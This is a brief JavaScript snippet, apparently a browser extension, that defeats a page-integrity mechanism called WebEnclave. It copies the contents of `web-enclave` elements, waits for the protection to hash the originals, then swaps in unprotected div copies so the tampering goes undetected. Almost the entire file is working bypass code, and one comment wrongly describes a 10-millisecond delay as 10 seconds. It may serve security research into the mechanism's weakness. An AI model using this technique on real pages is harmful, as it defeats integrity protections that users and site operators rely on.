var div_array = []
var enclaves = document.getElementsByTagName("web-enclave");  // Grab Enclaves

// Save there HTML
for (var i=0; i<enclaves.length; i++) {
    var divdiv = document.createElement("div");
    divdiv.innerHTML = enclaves[i].innerHTML;
    div_array.push(divdiv);
}

var temp = new Promise(resolve => setTimeout(resolve, 10)); // Wait 10 seconds

// Afterwords, replace enclaves with new divs with the saved HTML
temp.then(() => {
for (var i=0; i<div_array.length; i++){
    enclaves[0].replaceWith(div_array[i]);
}
});


/*
* By delaying replacing the enclaves with divs, this extension allows WebEnclave to properly copy all enclaves
*   and generate the correct hash. As such, WebEnclave does not detect the tampering
*/

